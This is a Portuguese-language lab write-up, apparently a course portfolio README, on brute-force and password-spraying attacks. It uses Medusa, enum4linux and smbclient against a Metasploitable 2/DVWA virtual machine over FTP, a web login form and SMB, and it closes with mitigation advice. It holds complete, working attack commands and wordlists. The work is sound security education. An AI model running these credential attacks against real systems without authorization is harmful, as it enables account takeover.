# 🛡️ Simulação de Ataques de Força Bruta com Kali Linux e Medusa

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Security](https://img.shields.io/badge/Cybersecurity-Pentest-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Concluído-brightgreen?style=for-the-badge)

## 📋 Sobre o Projeto

Este repositório documenta o projeto prático desenvolvido durante o desafio da **DIO (Digital Innovation One)** sobre segurança ofensiva e auditoria de credenciais. O objetivo principal é simular ataques de força bruta (*Brute Force*) e pulverização de senhas (*Password Spraying*) em um ambiente controlado e isolado, compreendendo como essas vulnerabilidades são exploradas e como implementar medidas eficazes de mitigação.

> ⚠️ **Aviso Legal (Disclaimer):** Todos os testes e comandos documentados neste projeto foram executados exclusivamente em um ambiente virtualizado, isolado e de laboratório próprio. A execução dessas técnicas contra sistemas sem autorização prévia e explícita é ilegal e antiética.

---

## 🎯 Objetivos de Aprendizagem

- Compreender o funcionamento de ataques de força bruta em diferentes protocolos e serviços (FTP, HTTP/Web e SMB).
- Utilizar o **Kali Linux** e a ferramenta **Medusa** para testes de auditoria de senhas.
- Realizar enumeração de usuários e validação pós-exploração de acessos.
- Documentar processos técnicos de forma estruturada para compor portfólio em cibersegurança.
- Propor medidas defensivas (hardening) para mitigar os ataques simulados.

---

## 🖥️ Configuração do Ambiente (Laboratório)

O laboratório foi estruturado utilizando o **Oracle VM VirtualBox** com duas máquinas virtuais configuradas em rede isolada (**Host-Only Adapter**), garantindo que o tráfego de ataque não saia para a rede externa:

1. **Máquina Atacante:** Kali Linux
2. **Máquina Alvo (Vulnerável):** Metasploitable 2 (incluindo o serviço web DVWA - *Damn Vulnerable Web Application*)

### Reconhecimento Inicial
Para identificar o endereço IP da máquina alvo (`Metasploitable 2`) na rede interna, foi utilizado o comando de verificação de interfaces de rede no terminal do alvo:

```bash
ip a
```
* **IP do Alvo Identificado:** `192.168.56.101`

---

## 🛠️ Execução dos Cenários de Ataque

### 1. Preparação das Wordlists Iniciais
Para os primeiros testes, foram criadas listas simples de usuários e senhas utilizando o comando `echo` no Kali Linux:

```bash
# Criando a wordlist de senhas
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt

# Criando a wordlist de usuários
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
```

---

### 2. Cenário 1: Ataque de Força Bruta em FTP

O protocolo FTP (File Transfer Protocol) transmite dados sem criptografia e, se não possuir bloqueio de tentativas, torna-se um alvo fácil para ataques automatizados.

#### Comando Utilizado (Medusa)
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
* `-h`: Define o IP do host alvo.
* `-U`: Especifica o arquivo com a lista de usuários.
* `-P`: Especifica o arquivo com a lista de senhas.
* `-M ftp`: Define o módulo do serviço a ser atacado (FTP).
* `-t 6`: Define o número de threads simultâneas (velocidade/paralelismo).

#### Validação do Acesso
Após o Medusa identificar a credencial válida (`msfadmin` : `msfadmin`), o acesso foi validado conectando-se diretamente ao servidor FTP:

```bash
ftp 192.168.56.101
```

---

### 3. Cenário 2: Automação de Tentativas em Formulário Web (DVWA)

Neste cenário, o objetivo foi explorar a interface de autenticação web do **DVWA** hospedado no Metasploitable 2, utilizando o módulo `web-form` do Medusa para testar credenciais via requisições HTTP.

#### Comando Utilizado (Medusa)
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```
*(Nota: Os parâmetros exatos do módulo `-m` variam conforme a estrutura do formulário HTML e o cookie de sessão/nível de segurança configurado no DVWA, como `security=low`).*

#### Validação do Acesso
Com as credenciais descobertas (ex: `admin` : `password`), o acesso foi validado diretamente pelo navegador web acessando `http://192.168.56.101/dvwa/login.php`.

---

### 4. Cenário 3: Enumeração e Password Spraying em SMB

Diferente do força bruta tradicional (que testa várias senhas para um único usuário), o **Password Spraying** testa uma única senha comum contra vários usuários antes de passar para a próxima senha, evitando o bloqueio de contas (*Account Lockout*).

#### Etapa A: Enumeração de Usuários com Enum4linux
Antes de atacar o serviço SMB (Server Message Block), foi realizada a enumeração para descobrir usuários válidos no sistema alvo, salvando a saída para análise:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
Para analisar o arquivo gerado com paginação e identificar os nomes de usuários locais:
```bash
less enum4_output.txt
```

#### Etapa B: Criação das Wordlists Específicas
Com base nos usuários enumerados, foram criadas listas direcionadas:

```bash
# Lista de usuários identificados
echo -e 'user\nmsfadmin\nservice' > smb_users.txt

# Lista de senhas comuns para pulverização
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```

#### Etapa C: Execução do Password Spraying com Medusa
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
* `-M smbnt`: Módulo para autenticação SMB/Windows.
* `-t 2`: Limita o número de threads por host para evitar travamentos ou bloqueios.
* `-T 50`: Define o total de hosts/threads globais.

#### Etapa D: Validação do Acesso via SMBClient
Com a credencial válida em mãos, foi utilizado o cliente SMB para listar e acessar os compartilhamentos disponíveis no alvo:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Recomendações de Mitigação (Defesa)

Para proteger ambientes reais contra os ataques simulados neste laboratório, recomendam-se as seguintes contramedidas:

1. **Política de Senhas Fortes:** Exigir senhas complexas (mínimo de 12 caracteres, combinando letras maiúsculas, minúsculas, números e símbolos) e proibir o uso de senhas padrão ou presentes em listas públicas vazadas.
2. **Bloqueio de Conta e Rate Limiting:** Configurar políticas de *Account Lockout* após um número limite de tentativas falhas (ex: 5 tentativas) e implementar atrasos progressivos (*throttling*) entre requisições de login.
3. **Autenticação Multifator (MFA):** Implementar MFA em serviços web, VPNs e acessos administrativos, tornando credenciais vazadas ou descobertas via força bruta insuficientes para o acesso.
4. **Uso de CAPTCHA e WAF:** Em formulários web, utilizar mecanismos de CAPTCHA após tentativas falhas e configurar um *Web Application Firewall* (WAF) para detectar e bloquear padrões automatizados de ferramentas como o Medusa.
5. **Desativação de Protocolos Inseguros e Hardening:** Substituir o FTP tradicional por **SFTP** ou **FTPS** (criptografados) e restringir o acesso ao protocolo **SMB** apenas a redes internas autorizadas, desativando versões legadas (como SMBv1) e impedindo a enumeração anônima (*Null Sessions*).
6. **Monitoramento e Alertas (SIEM):** Configurar ferramentas como o **Fail2Ban** para banir automaticamente endereços IP que gerem múltiplos erros de autenticação nos logs do sistema.

---
